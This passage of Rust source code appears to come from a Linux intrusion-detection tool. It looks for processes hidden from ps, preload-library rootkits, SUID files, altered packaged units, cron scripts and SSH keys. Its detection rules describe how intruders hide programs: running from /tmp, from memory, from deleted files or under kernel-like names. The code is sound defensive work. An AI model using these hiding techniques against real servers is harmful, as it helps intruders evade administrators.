    for folder in ["/usr/lib/systemd/system", "/lib/systemd/system", "/usr/lib/systemd/user"] {
        // `/lib` is a link to `/usr/lib` on most servers
        if folder.starts_with("/lib") && Path::new("/lib").is_symlink() {
            continue;
        }
        for (path, is_folder) in entries(folder) {
            if !is_folder {
                out.push(path);
            } else if path.ends_with(".d") {
                // additions to a unit: `ssh.service.d/x.conf`
                out.extend(entries(&path).into_iter().filter(|(_, is_folder)| !is_folder).map(|(path, _)| path));
            }
        }
    }
    out
}

fn folders_in(folder: &str) -> Option<Vec<String>> {
    let dir = std::fs::read_dir(folder).ok()?;
    Some(dir.flatten().filter(|e| e.file_type().is_ok_and(|t| t.is_dir())).filter_map(|e| e.file_name().into_string().ok()).collect())
}

pub fn has_baseline() -> bool {
    Path::new(BASELINE).exists() || sys::read_file_maybe_root(BASELINE).is_some()
}

/// `seconds`: how long the search for SUID files may take.
pub fn load_state(seconds: u32) -> IntrusionState {
    let mut s = IntrusionState { root: sys::root_reads_available(), now: sys::epoch_now(), ..IntrusionState::default() };
    if !s.root {
        return s;
    }
    let before = seen_directly();
    let look = parse_look(&read_script(LOOK, &[], 15).0);
    let mut hidden = hidden_programs(&before, &look.listed, &stat_of).filter(|_| look.complete);
    if hidden.as_ref().is_some_and(|list| !list.is_empty()) {
        // the shell makes a list of its own: what is missing in both does not want to be seen
        let again = read_script("printf '%s\\n' /proc/[0-9]*", &[], 10).0;
        let ids: BTreeSet<u32> = again.lines().filter_map(|l| l.strip_prefix("/proc/")?.parse().ok()).collect();
        hidden =
            hidden_programs(&before, &ids, &stat_of).map(|list| list.into_iter().filter(|(pid, _)| !look.listed.contains(pid)).collect());
    }
    if hidden.is_none() || look.processes.is_empty() {
        s.gaps.push(PROGRAMS);
    }
    s.hidden = hidden.unwrap_or_default();
    s.passwd = sys::read_passwd();
    s.groups = sys::read_group();
    if s.passwd.is_empty() {
        s.gaps.push(ACCOUNTS);
    }
    s.passwords = look.passwords;
    // sq itself may have been put into /tmp to try it
    s.processes = look.processes.into_iter().filter(|p| p.pid != std::process::id()).collect();
    load_details(&mut s.processes);
    let mounts = parse_mounts(&std::fs::read_to_string("/proc/self/mountinfo").unwrap_or_default());
    let lingering = names_in(LINGERING).unwrap_or_default().into_iter().map(|name| name.replace("\\\\", "\\"));
    let mut names: BTreeSet<String> = look.crontabs.into_iter().chain(lingering).collect();
    names.extend(look.key_files.split_whitespace().flat_map(named_there));
    let running = s.processes.iter().filter(|p| p.owner() != Owner::Container).filter_map(|p| p.uid).collect();
    let directory = load_directory(&s.passwd, &Traces { names, homes: look.homes, running }, &mounts);
    if !directory.answered && !s.gaps.contains(&ACCOUNTS) {
        s.gaps.push(ACCOUNTS);
    }
    (s.directory, s.running, s.fetched) = (directory.here, directory.running, directory.fetched);
    let people: Vec<PasswdEntry> = s.people().cloned().collect();
    let builders: Vec<u32> = people.iter().filter(|p| is_one_of(BUILDERS, &p.name)).map(|p| p.uid).collect();
    let known: BTreeSet<u32> = people.iter().map(|p| p.uid).chain(s.running.keys().copied()).collect();
    for p in &mut s.processes {
        p.builds = p.uid.is_some_and(|uid| builders.contains(&uid));
        p.local = p.uid.is_some_and(|uid| uid > 65_535 && known.contains(&uid));
    }
    s.installing = s.processes.iter().any(Process::installs);
    s.own_program = own_program();
    if s.processes.iter().any(|p| container_id(&p.cgroup).is_some()) {
        let known = docker::list_containers().unwrap_or_default();
        let ids: Vec<String> = s.processes.iter().filter_map(|p| container_id(&p.cgroup)).map(String::from).collect();
        s.containers = ids.into_iter().map(|id| (id.clone(), container_name(&id, &known))).collect();
    }
    // there, but not to be read: damaged, not missing
    let recorded = sys::read_file_maybe_root(BASELINE).or_else(|| has_baseline().then(String::new));
    s.baseline = Baseline::parse(recorded.as_deref());

    s.key_files = key_files(&look.key_files, &people);
    let (system, own) = patterns(&people, &s.key_files, &lingers);
    let mut first = collect(&system, OF_SYSTEM);
    s.preload = preload_directly();
    if hides_itself(s.preload.as_deref(), &first) {
        // it may have been written just now: once more
        let again = collect(&[PRELOAD.to_string()], OF_SYSTEM);
        s.preload = preload_directly();
        s.preload_hidden = hides_itself(s.preload.as_deref(), &again);
    }
    let (theirs, unread) = collect_own(&own, &collect);
    first.add(theirs);
    s.unread = unread;
    let (special, unsearched) = search(seconds, &mounts);
    s.special = special;
    s.unsearched = unsearched;
    let modules = login_modules();
    let programs = login_programs();
    let units = system_units();

    // ask dpkg once, for everything that is there and everything it starts
    let started = scripts_of_jobs(&first.files, &people, &|path| s.account_of(path).map(String::from));
    let mut wanted: BTreeSet<String> = first.files.iter().flat_map(|f| [Some(f.path.clone()), f.link.clone()]).flatten().collect();
    wanted.extend(s.special.iter().map(|p| p.path.clone()));
    wanted.extend(modules.iter().chain(&units).cloned());
    wanted.extend(started.of_system.iter().chain(started.of_accounts.values().flatten()).map(|(_, script)| script.clone()));
    wanted.extend(programs.iter().cloned());
    let forced = first.files.iter().find(|f| f.path == PRELOAD).map(|f| f.content.clone()).or(s.preload.clone()).unwrap_or_default();
    let folders = library_folders();
    let names = libraries(&forced).into_iter().map(String::from).chain(first.files.iter().flat_map(libraries_in)).collect();
    s.libraries = library_files(names, &folders, &are_there);
    wanted.extend(s.libraries.values().cloned().chain([SSHD_CONFIG_SHIPPED.to_string()]));
    s.packages = Packages::load(&wanted);
    if !s.packages.known {
        s.gaps.push(PACKAGES);
    }

    let rules = first.files.iter().filter(|f| f.path.starts_with("/etc/sudoers"));
    let included = rules.flat_map(|f| sudoers::includes(&format!("### FILE {}\n{}", f.path, f.content)));
    s.more_sudo = included.filter(|path| !matches!(path.as_str(), "/etc/sudoers" | "/etc/sudoers.d")).collect();
    // units in the folders of the packages: those that none of them brought, and those that are not as it brought them
    let mut in_time = true;
    let mut checksums = |tool: &str, paths: &[String]| {
        let (sums, whole) = checksums(tool, paths);
        in_time &= whole;
        sums
    };
    let (packaged, mut second): (Vec<String>, Vec<String>) = units.into_iter().partition(|u| s.packages.owner(u).is_some());
    let sums = checksums("md5sum", &packaged);
    second.extend(packaged.into_iter().filter(|u| sums.get(u).is_some_and(|md5| s.packages.is_original(u, md5) == Some(false))));
    let mut second: Vec<String> = second.iter().map(|u| exactly(u)).collect();
    second.extend(s.more_sudo.iter().flat_map(|p| [exactly(p), format!("{}/*", exactly(p))]));
    let second = collect(&second, OF_SYSTEM);
    let more = second.files.iter().flat_map(libraries_in).filter(|name| !s.libraries.contains_key(name)).collect();
    let more = library_files(more, &folders, &are_there);
    if !more.is_empty() {
        s.packages.files.extend(Packages::load(&more.values().cloned().collect()).files);
        s.libraries.extend(more);
    }
    first.add(second);
    let known = |path: &str| s.account_of(path).is_none();
    let (mine, theirs): (Vec<String>, Vec<String>) = first.unread.iter().cloned().partition(|path| known(path));
    let of_others: Vec<String> = theirs.iter().filter_map(|path| s.account_of(path)).map(String::from).collect();
    if !first.complete || !mine.is_empty() {
        s.gaps.push(FILES);
    }
    let (mine, theirs): (Vec<String>, Vec<String>) = first.odd_names.into_iter().partition(|path| s.account_of(path).is_none());
    let of_odd_names: Vec<String> = theirs.iter().filter_map(|path| s.account_of(path)).map(String::from).collect();
    s.odd_names = mine;
    s.unread.extend(of_others.into_iter().chain(of_odd_names));
    s.too_long = first.too_long;
    s.files = first.files;
    s.git_programs = load_git_programs(&s);
    let keys = s.read_keys();
    s.unread.extend(keys.too_many.iter().cloned());
    s.keys = Some(keys);
    // nobody needs these any more, and they can be long
    let (files, key_files) = (&mut s.files, &s.key_files);
    files.iter_mut().filter(|f| key_files.contains_key(&f.path)).for_each(|f| f.content = String::new());

    // scripts that jobs start: one step deep
    let own = |list: Starts| -> Starts { list.into_iter().filter(|(_, script)| s.packages.owner(script).is_none()).collect() };
    let ScriptsOfJobs { of_system, of_accounts, of_shell, too_many, whole } = started;
    let (mine, theirs) = (own(of_system), of_accounts.into_iter().map(|(account, list)| (account, own(list))).collect());
    let read_scripts = |paths: &[String], all: usize| {
        let (sure, others): (Vec<String>, Vec<String>) = paths.iter().cloned().partition(|path| of_shell.contains(path));
        read_scripts_up_to((SCRIPT_AT_MOST, all), &sure, &others)
    };
    let (found, all_read) = read_started(&mine, SCRIPTS_OF_SYSTEM, &read_scripts);
    s.scripts = found;
    if !whole || !all_read {
        s.gaps.push(SCRIPTS);
    }
    let (found, unread) = read_started_by(theirs, &read_scripts);
    s.scripts.extend(found);
    s.unread.extend(unread.into_iter().chain(too_many));

    let foreign: Vec<String> = modules.iter().filter(|m| s.packages.owner(m).is_none()).cloned().collect();
    s.special.extend(foreign.iter().map(|m| Special { path: m.clone(), ..Special::default() }));
    let own: Vec<String> = s.own_programs().map(|p| p.path.clone()).collect();
    let sums = checksums("sha256sum", &own);
    for p in &mut s.special {
        p.sha256 = sums.get(&p.path).cloned().unwrap_or_default();
    }
    let checked: BTreeSet<String> = programs
        .into_iter()
        .chain(modules)
        .chain(s.special.iter().map(|p| p.path.clone()))
        .chain(s.libraries.values().cloned())
        .filter(|p| s.packages.owner(p).is_some())
        .collect();
    s.login_programs = checksums("md5sum", &checked.into_iter().collect::<Vec<_>>());
    let foreign = s.libraries.iter().filter(|(name, file)| s.library_from(name).is_none() && s.account_of(file).is_none());
    let foreign: BTreeSet<String> = foreign.map(|(_, file)| file.clone()).collect();
    s.library_sums = checksums("sha256sum", &foreign.into_iter().collect::<Vec<_>>());
    if !in_time {
        s.gaps.push(SUMS);
    }
    let changed: BTreeSet<String> = s.new_rights().iter().filter_map(|p| s.packages.owner(&p.path)).map(String::from).collect();
    s.unpacked = load_unpacked(&changed);
    let log = |path: &str| sys::read_text(path).unwrap_or_default();
    s.upgrades = parse_dpkg_log(&format!("{}\n{}", log("/var/log/dpkg.log.1"), log("/var/log/dpkg.log")));
    s
}

/// When dpkg wrote the lists of these packages. The log of dpkg says it too, but only for the last weeks.
fn load_unpacked(packages: &BTreeSet<String>) -> BTreeMap<String, String> {
    const LISTS: &str = r#"cd /var/lib/dpkg/info && for p in "$@"; do
  find "$p.list" "$p":*.list -maxdepth 0 -printf "$p\t%TY-%Tm-%Td %TH:%TM\n"
done"#;
    if packages.is_empty() {
        return BTreeMap::new();
    }
    let out = read_script(LISTS, &packages.iter().cloned().collect::<Vec<_>>(), 10).0;
    out.lines().filter_map(|l| l.split_once('\t')).map(|(package, date)| (package.to_string(), date.to_string())).collect()
}

/// The programs of git servers that keys name, for each account that can't change them.
fn load_git_programs(s: &IntrusionState) -> BTreeSet<(String, String)> {
    /// An account can name as many as it likes, a server has one: so many of one account, and of all.
    const MOST: usize = 10;
    const MOST_OF_ALL: usize = 50;
    let mut asked: BTreeMap<&str, BTreeSet<String>> = BTreeMap::new();
    for f in &s.files {
        let Some(account) = s.key_files.get(&f.path) else {
            continue;
        };
        let list = asked.entry(account).or_default();
        for line in f.content.lines().filter_map(ssh_keys::parts) {
            if let Some(program) = git_program(line.options).filter(|_| list.len() < MOST) {
                list.insert(program);
            }
        }
    }
    let programs: BTreeSet<&String> = asked.values().flatten().collect();
    if programs.is_empty() {
        return BTreeSet::new();
    }
    let namei = read_script(WAY_TO, &programs.into_iter().take(MOST_OF_ALL).cloned().collect::<Vec<_>>(), 10).0;
    let mut out = BTreeSet::new();
    for (name, programs) in asked {
        let Some(account) = s.people().find(|p| p.name == name) else {
            continue;
        };
        // two accounts can have one id
        let same = s.people().filter(|p| p.uid == account.uid);
        let names: BTreeSet<String> = same.map(|p| p.name.clone()).chain([account.uid.to_string()]).collect();
        let is_in = |g: &&GroupEntry| g.gid == account.gid || g.members.iter().any(|m| names.contains(m));
        let others = s.groups.iter().filter(|g| !is_in(g)).map(|g| g.name.as_str()).collect();
        let safe = out_of_reach(&namei, &names, &others);
        out.extend(programs.into_iter().filter(|p| safe.contains(p)).map(|p| (name.to_string(), p)));
    }
    out
}

/// What shows that an account has something on this server.
struct Traces {
    /// The names of crontabs and the like.
    names: BTreeSet<String>,
    /// The owners of home folders, and of programs that run.
    homes: BTreeSet<u32>,
    running: BTreeSet<u32>,
}

/// The accounts that are not in /etc/passwd.
struct Directory {
    /// Those that have files here.
    here: Vec<PasswdEntry>,
    running: BTreeMap<u32, String>,
    fetched: BTreeSet<String>,
    /// There was an answer about everybody.
    answered: bool,
}

/// Most directories don't list their accounts: those that left a trace here are asked for by name or id.
fn load_directory(local: &[PasswdEntry], traces: &Traces, mounts: &[Mount]) -> Directory {
    /// So many are asked for.
    const MOST: usize = 2_000;
    let mut all = sys::read_all_passwd();
    let (names, ids): (BTreeSet<&str>, BTreeSet<u32>) = all.iter().map(|p| (p.name.as_str(), p.uid)).unzip();
    let ids = traces.homes.union(&traces.running).filter(|id| !ids.contains(id)).map(u32::to_string);
    let names = traces.names.iter().filter(|n| !names.contains(n.as_str()) && !n.starts_with('-')).cloned();
    let asked: Vec<String> = ids.chain(names).take(MOST).map(|word| util::shell_single_quote(&word)).collect();
    let mut answered = true;
    if !asked.is_empty() && sys::command_exists("getent") {
        let answer = util::capture(&format!("timeout 10 getent passwd {}", asked.join(" "))).unwrap_or_default();
        // `timeout` ended it
        answered = answer.code != 124;
        all = sys::merge_passwd(all, sys::parse_passwd(&answer.stdout));
    }
    let known: BTreeSet<&str> = local.iter().map(|p| p.name.as_str()).collect();
    all.retain(|p| !known.contains(p.name.as_str()));
    let running = all.iter().filter(|p| traces.running.contains(&p.uid)).map(|p| (p.uid, p.name.clone())).collect();
    let (here, mut fetched) = with_files_here(all, &traces.names, mounts);
    // most directories don't say who has one there
    fetched.extend(mounts.iter().filter(|m| m.kind == "autofs" && m.indirect && below(&m.point, "/home")).map(|m| m.point.clone()));
    Directory { here, running, fetched, answered }
}

/// Of these accounts, those that have files on this server, and the folders where an automounter brings the home folders
/// of others.
fn with_files_here(all: Vec<PasswdEntry>, named: &BTreeSet<String>, mounts: &[Mount]) -> (Vec<PasswdEntry>, BTreeSet<String>) {
    let mut lists: HashMap<String, Option<BTreeSet<String>>> = HashMap::new();
    let mut fetched = BTreeSet::new();
    let mut is_here = |home: &str| {
        let Some((parent, name)) = home.trim_end_matches('/').rsplit_once('/').filter(|(_, name)| !name.is_empty()) else {
            return false;
        };
        let brings = |m: &&Mount| m.kind == "autofs" && (m.point == home.trim_end_matches('/') || (m.indirect && below(home, &m.point)));
        if let Some(mount) = mounts.iter().find(brings) {
            fetched.insert(mount.point.clone());
            return false;
        }
        let list = lists.entry(parent.to_string()).or_insert_with(|| names_in(if parent.is_empty() { "/" } else { parent }));
        list.as_ref().map_or_else(|| is_there(home), |names| names.contains(name))
    };
    let here = all.into_iter().filter(|p| named.contains(&p.name) || is_here(&p.home)).collect();
    (here, fetched)
}

/// What is in a folder; nothing in one that is not there. `None`: it can't be looked at.
fn names_in(folder: &str) -> Option<BTreeSet<String>> {
    match std::fs::read_dir(folder) {
        Ok(dir) => Some(dir.flatten().filter_map(|e| e.file_name().into_string().ok()).collect()),
        Err(e) => (e.kind() == std::io::ErrorKind::NotFound).then(BTreeSet::new),
    }
}

/// `/etc/ssh/keys/%u`: each file there has the name of an account.
fn named_there(key_files: &str) -> BTreeSet<String> {
    let folder = key_files.strip_suffix("/%u").filter(|f| f.starts_with('/') && !f.contains('%'));
    folder.and_then(names_in).unwrap_or_default()
}

/// (the file of the job, a script that it starts)
type Starts = Vec<(String, String)>;
/// The same with the content of the script.
type Started = Vec<(String, String, String)>;
/// Reads scripts: so many bytes of all of them at most, and whether that was enough.
type ReadUpTo<'a> = &'a dyn Fn(&[String], usize) -> (Vec<Script>, bool);

/// So many bytes of a script are read, of all that the server's own jobs start, and of those of the accounts: in one go,
/// and of each when they are read one by one. Any account can name as many long files as it likes.
const SCRIPT_AT_MOST: usize = 512 << 10;
const SCRIPTS_OF_SYSTEM: usize = 32 << 20;
const SCRIPTS_OF_ACCOUNTS: usize = 16 << 20;
const SCRIPTS_OF_ACCOUNT: usize = 4 << 20;

/// The scripts that jobs start: each one once, with the first job that does. Those of the server come before those that
/// an account can write. One that two accounts name stands in the list of both: what one of them has may be too much.
#[derive(Default)]
struct ScriptsOfJobs {
    of_system: Starts,
    of_accounts: BTreeMap<String, Starts>,
    /// A shell reads them, whatever they look like.
    of_shell: BTreeSet<String>,
    /// The accounts whose jobs name more than sq looks for.
    too_many: BTreeSet<String>,
    /// Those of the server are all of them.
    whole: bool,
}

fn scripts_of_jobs(files: &[File], people: &[PasswdEntry], account_of: &dyn Fn(&str) -> Option<String>) -> ScriptsOfJobs {
    /// Of the server, and of one account: a web server has a job for each of its sites.
    const MOST: usize = 5_000;
    const MOST_OF_ACCOUNT: usize = 500;
    let mut out = ScriptsOfJobs { whole: true, ..ScriptsOfJobs::default() };
    let mut of_server: BTreeSet<String> = BTreeSet::new();
    let mut of_account: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    let (mine, theirs): (Vec<_>, Vec<_>) = files.iter().map(|f| (f, account_of(&f.path))).partition(|(_, account)| account.is_none());
    for (f, account) in mine.into_iter().chain(theirs) {
        let (list, most) = match &account {
            Some(name) if out.too_many.contains(name) => continue,
            Some(name) => (out.of_accounts.entry(name.clone()).or_default(), MOST_OF_ACCOUNT),
            None => (&mut out.of_system, MOST),
        };
        let (scripts, mut whole) = started_scripts(f, people);
        let mut own = account.as_ref().map(|name| of_account.entry(name.clone()).or_default());
        for (script, how) in scripts {
            let known = of_server.contains(&script) || own.as_ref().is_some_and(|own| own.contains(&script));
            if known {
                out.of_shell.extend((how == Named::Read).then_some(script));
            } else if list.len() < most {
                out.of_shell.extend((how == Named::Read).then(|| script.clone()));
                own.as_mut().map_or(&mut of_server, |own| *own).insert(script.clone());
                list.push((f.path.clone(), script));
            } else {
                whole = false;
                break;
            }
        }
        match account.filter(|_| !whole) {
            Some(name) => drop(out.too_many.insert(name)),
            None => out.whole &= whole,
        }
    }
    out
}

/// The content of scripts that jobs start, so many bytes of all of them, and whether that is all.
fn read_started(started: &[(String, String)], most: usize, read: ReadUpTo) -> (Started, bool) {
    let mut seen: BTreeSet<&String> = BTreeSet::new();
    let paths: Vec<String> = started.iter().map(|(_, script)| script).filter(|script| seen.insert(script)).cloned().collect();
    let (texts, whole) = read(&paths, most);
    let mut texts: BTreeMap<String, String> = texts.into_iter().map(|t| (t.path, t.text)).collect();
    (started.iter().filter_map(|(job, script)| Some((job.clone(), script.clone(), texts.remove(script)?))).collect(), whole)
}

/// The same for the jobs of accounts, and the accounts that have too much, or something that does not answer: all in one
/// go, and one by one when that does not get to the end.
fn read_started_by(jobs: BTreeMap<String, Starts>, read: ReadUpTo) -> (Started, BTreeSet<String>) {
    /// Seconds for the way one by one, and how much text all of them may have together then.
    const PATIENCE: u64 = 60;
    const MOST: usize = 2 * SCRIPTS_OF_ACCOUNTS;
    let mut unread: BTreeSet<String> = BTreeSet::new();
    let (all, whole) = read_started(&jobs.values().flatten().cloned().collect::<Vec<_>>(), SCRIPTS_OF_ACCOUNTS, read);
    if whole {
        return (all, unread);
    }
    let began = std::time::Instant::now();
    let mut out = Started::new();
    let mut known: BTreeSet<String> = BTreeSet::new();
    let mut left = MOST;
    for (account, mut list) in jobs {
        // another account names it too, and there it was read
        list.retain(|(_, script)| !known.contains(script));
        if list.is_empty() {
            continue;
        }
        let most = if began.elapsed().as_secs() < PATIENCE { SCRIPTS_OF_ACCOUNT.min(left) } else { 0 };
        let (found, whole) = if most > 0 { read_started(&list, most, read) } else { (Started::new(), false) };
        left = left.saturating_sub(found.iter().map(|(.., text)| text.len()).sum());
        known.extend(found.iter().map(|(_, script, _)| script.clone()));
        out.extend(found);
        if !whole {
            unread.insert(account);
        }
    }
    (out, unread)
}

/// The scripts a cron job, service or login script starts, how they are named there, and whether these are all of them.
fn started_scripts(f: &File, people: &[PasswdEntry]) -> (Vec<(String, Named)>, bool) {
    let home = |account: &str| people.iter().find(|p| p.name == account).map(|p| p.home.clone()).unwrap_or_default();
    let folder_of = |path: &str| path.rsplit_once('/').map_or("", |(folder, _)| folder).to_string();
    let (mut scripts, whole) = match Area::of(&f.path, &[]) {
        Some(Area::Cron) => {
            // one for each account that the file names
            let lists: Vec<_> = cron_sources(&f.path, &f.content, &home).iter().map(|s| files_in(&s.text, &s.here)).collect();
            let whole = lists.iter().all(|(_, whole)| *whole);
            (lists.into_iter().flat_map(|(list, _)| list).collect(), whole)
        }
        Some(Area::Unit) => {
            let home = home(Some(unit_value(&f.content, "User")).filter(|u| !u.is_empty()).as_deref().unwrap_or("root"));
            let folder = unit_value(&f.content, "WorkingDirectory").trim_start_matches('-').replace("%h", &home);
            let folder = if folder == "~" { home.clone() } else { folder };
            let text: Vec<String> = unit_commands(&f.content).into_iter().map(|(_, c)| c.replace("%h", &home)).collect();
            files_in(&text.join("\n"), &Here { folder, home, script: String::new() })
        }
        Some(Area::Boot) => files_in(&f.content, &Here { folder: "/".to_string(), home: home("root"), script: folder_of(&f.path) }),
        Some(Area::Home) => {
            let home = HOME_FILES.iter().find_map(|end| f.path.strip_suffix(end)).unwrap_or_default().to_string();
            files_in(&f.content, &Here { folder: home.clone(), script: home.clone(), home })
        }
        // for everybody: nobody knows in which folder, or with which home
        Some(Area::Login) => files_in(&f.content, &Here { script: folder_of(&f.path), ..Here::default() }),
        _ => (Vec::new(), true),
    };
    if matches!(Area::of(&f.path, &[]), Some(Area::Home | Area::Login)) {
        // most of what they name are folders for a path, and files for aliases
        scripts.retain(|(_, how)| *how != Named::Mentioned);
    }
    (scripts, whole)
}

fn search(seconds: u32, mounts: &[Mount]) -> (Vec<Special>, Vec<String>) {
    let folders = search_folders(mounts, &folders_in);
    if folders.is_empty() {
        return (Vec::new(), vec!["/".to_string()]);
    }
    // half of the processors: other programs need the disk too
    let parallel = std::thread::available_parallelism().map_or(1, |n| (n.get() / 2).clamp(1, 4));
    let mut args = vec![seconds.to_string(), parallel.to_string(), search_one(STRONG_GROUPS)];
    args.extend(folders.iter().cloned());
    let (found, done) = parse_search(&read_script(SEARCH, &args, seconds + 5).0);
    let left = folders.into_iter().filter(|f| !done.contains(f)).map(|f| f.trim_start_matches("flat:").to_string());
    (found, left.collect())
}

/// Do the tools of this server show less of /etc/ld.so.preload than is there? `direct`: as sq itself reads it, `None` when
/// it is there and only root may read it.
fn hides_itself(direct: Option<&str>, shown: &Collected) -> bool {
    let unread = shown.too_long.iter().chain(&shown.unread).any(|p| p == PRELOAD);
    let file = shown.files.iter().find(|f| f.path == PRELOAD);
    let seen = file.map(|f| libraries(&f.content)).unwrap_or_default();
    let less = direct.map_or(file.is_none(), |text| libraries(text).iter().any(|lib| !seen.contains(lib)));
    shown.complete && !unread && less
}

/// The libraries named in /etc/ld.so.preload.
fn libraries(preload: &str) -> Vec<&str> {
    preload.lines().filter(|l| !l.trim_start().starts_with('#')).flat_map(|l| l.split([' ', '\t', ':'])).filter(|w| !w.is_empty()).collect()
}

/// The folders in which the loader looks for a library that is named without one.
fn library_folders() -> Vec<String> {
    let kinds: Vec<String> = folders_in("/usr/lib").unwrap_or_default().into_iter().filter(|name| name.contains("-linux-")).collect();
    let mut out: Vec<String> = Vec::new();
    for top in ["/usr/local/lib", "/lib", "/usr/lib"] {
        out.extend(kinds.iter().map(|kind| format!("{}/{}", top, kind)));
        out.push(top.to_string());
    }
    out
}

/// Is there something at this path, also when only root may see what?
fn is_there(path: &str) -> bool {
    std::fs::symlink_metadata(path).map_or_else(|e| e.kind() == std::io::ErrorKind::PermissionDenied, |_| true)
}

/// Which of these paths are there, also when only root may see what. An account can name one on a disk that never answers:
/// what is not known in time counts as there.
fn are_there(paths: &[String]) -> Vec<bool> {
    const THERE: &str = r#"for p in "$@"; do
  if [ -e "$p" ] || [ -L "$p" ]; then echo y
  else case $(LC_ALL=C ls -d -- "$p" 2>&1) in *': Permission denied') echo y ;; *) echo n ;; esac; fi
done"#;
    if paths.is_empty() {
        return Vec::new();
    }
    let out = read_script(THERE, paths, 10).0;
    let mut answers = out.lines();
    paths.iter().map(|_| answers.next() != Some("n")).collect()
}

/// The paths where a program that is told to load this library looks for it, one after the other. None: its name is in a
/// variable.
fn library_paths(name: &str, folders: &[String]) -> Vec<String> {
    // the loader's own word for `lib/x86_64-linux-gnu`
    let of_loader = ["$LIB", "${LIB}"].into_iter().find(|word| name.contains(word));
    let mut paths: Vec<String> = match of_loader {
        Some(word) => {
            folders.iter().filter_map(|f| f.strip_prefix("/usr/")).filter(|f| f.starts_with("lib")).map(|f| name.replace(word, f)).collect()
        }
        None if name.contains('/') => vec![name.to_string()],
        None => folders.iter().map(|folder| format!("{}/{}", folder, name)).collect(),
    };
    paths.retain(|path| path.starts_with('/') && !path.contains('$') && path.len() < 4_096);
    paths.into_iter().map(|path| resolve("/", &path)).collect()
}

/// Of the libraries with these names, those that are there, and the file that is loaded for each.
fn library_files(names: Vec<String>, folders: &[String], are_there: &dyn Fn(&[String]) -> Vec<bool>) -> BTreeMap<String, String> {
    /// So many paths are looked at, those of the first names. The others count as there.
    const MOST: usize = 2_000;
    let mut wanted: BTreeMap<String, Vec<String>> = BTreeMap::new();
    let mut asked: Vec<String> = Vec::new();
    for name in names {
        if let Entry::Vacant(new) = wanted.entry(name) {
            let paths = library_paths(new.key(), folders);
            asked.extend(paths.iter().take(MOST.saturating_sub(asked.len())).cloned());
            new.insert(paths);
        }
    }
    let answers = are_there(&asked);
    let missing: BTreeSet<&String> = asked.iter().zip(answers).filter(|(_, there)| !there).map(|(path, _)| path).collect();
    wanted.into_iter().filter_map(|(name, paths)| Some((name, paths.into_iter().find(|p| !missing.contains(p))?))).collect()
}

/// The names of the libraries that this file forces into programs.
fn libraries_in(f: &File) -> Vec<String> {
    Area::of(&f.path, &[]).map(|area| forced_libraries(&f.path, area, &f.content)).unwrap_or_default()
}

// ---------------------------------------------------------------------------------------------------------------------
// Review
// ---------------------------------------------------------------------------------------------------------------------

/// `look at it: sudo ls -l /proc/7/exe /proc/7/cwd`
fn look_at_program(pid: u32) -> String {
    let command = sys::sudo(&format!("ls -l /proc/{}/exe /proc/{}/cwd", pid, pid));
    format!("{} {}", color::gray("look at it:"), color::cyan(&command))
}

/// Programs that the tools of this server leave out of their lists.
fn review_hidden(s: &IntrusionState, f: &mut Vec<Finding>) {
    let mut by_name: BTreeMap<String, Vec<u32>> = BTreeMap::new();
    for (pid, name) in &s.hidden {
        by_name.entry(printable(&name.replace(char::is_control, "?"), 40)).or_default().push(*pid);
    }
    for (name, ids) in by_name {
        let list: Vec<String> = ids.iter().map(u32::to_string).collect();
        let text = format!("{} runs, but ps, ls and the other tools of this server do not show it", name);
        f.push(sys::fail(format!("hidden-process:{}", name), text).with_details(vec![
            color::gray(&format!(
                "process {}: a library that is forced into every program, or a changed kernel, hides it",
                some_of(&list, 5)
            )),
            look_at_program(ids[0]),
        ]));
    }
}

/// So many findings of one kind, or about the files of one account, get a line each. Everybody can start as many programs
/// and make as many files as they like: the rest is one more line.
const SHOWN: usize = 20;

/// The accounts whose files already have findings, and how many.
#[derive(Default)]
struct PerAccount<'a>(BTreeMap<&'a str, usize>);

impl<'a> PerAccount<'a> {
    /// Does one more finding about a file of this account get its own line? Those of root always do.
    fn has_room(&mut self, account: Option<&'a str>) -> bool {
        let Some(account) = account else {
            return true;
        };
        let count = self.0.entry(account).or_default();
        *count += 1;
        *count <= SHOWN
    }

    /// One more line for each account that has more: `what` follows the number.
    fn rest(self, key: &str, what: &str) -> Vec<Finding> {
        let more = self.0.into_iter().filter(|(_, n)| *n > SHOWN);
        more.map(|(account, n)| {
            let account = printable(account, 40);
            sys::warn(format!("{}:{}", key, account), format!("{} has {} more {}", account, n - SHOWN, what))
        })
        .collect()
    }
}

fn review_programs(s: &IntrusionState, f: &mut Vec<Finding>) {
    /// Kind, name, and what it is about: whose program it is and where it lies. Everybody can call a program as they like,
    /// so accepting one says nothing about another of the same name.
    type Program = (String, String, String);
    let mut found: BTreeMap<Program, Vec<(&Process, Verdict)>> = BTreeMap::new();
    let mut gone: BTreeSet<String> = BTreeSet::new();
    for p in &s.processes {
        let Some(v) = judge(p) else {
            continue;
        };
        let container = s.container(p);
        if v.kind == "runs-deleted" && v.level == Level::Info {
            gone.insert(if container.is_empty() { v.name } else { format!("{} in the container {}", v.name, container) });
            continue;
        }
        let place = if container.is_empty() { String::new() } else { format!("{}:", container) };
        let about = format!("{} {}", s.whose(p), without_random(&v.path));
        found.entry((v.kind.to_string(), format!("{}{}", place, v.name), about)).or_default().push((p, v));
    }
    let quiet = found.is_empty() && gone.is_empty() && s.hidden.is_empty();
    let mut found: Vec<_> = found.into_iter().collect();
    // the worst first, whatever it is called
    found.sort_by_key(|(_, list)| std::cmp::Reverse(list.iter().map(|(_, v)| v.level).max()));
    let mut findings: Vec<Finding> = Vec::new();
    let mut more: BTreeMap<String, (Level, usize)> = BTreeMap::new();
    let mut lines: BTreeMap<String, usize> = BTreeMap::new();
    for ((kind, name, about), list) in found {
        let Some((p, v)) = list.iter().max_by_key(|(p, v)| (v.level, p.age)) else {
            continue;
        };
        let line = lines.entry(kind.clone()).or_default();
        *line += 1;
        if *line > SHOWN {
            more.entry(kind).or_insert((v.level, 0)).1 += 1;
            continue;
        }
        let message = format!("{} {} ({}, for {})", v.name, v.text, s.whose(p), span(p.age));
        let why = match (v.kind, p.owner()) {
            ("runs-from-tmp" | "runs-from-memory", Owner::Person) => {
                "fine if this person is trying something out; an intruder with this account would do the same"
            }
            ("runs-from-memory", _) => "it never was a file on the disk: that is how intruders keep theirs from being found",
            ("runs-from-tmp", _) => {
                "programs of a server are not there, but every account can write there: that is where intruders start theirs"
            }
            ("runs-hidden", _) => "no package puts a hidden program there: the name begins with a dot so that ls does not show it",
            ("poses-as-kernel", _) => "the real ones have no program file: this name is there so that nobody looks twice",
            ("runs-deleted", _) => "no update puts programs there: an intruder deletes the file so that it is not found",
            _ => "",
        };
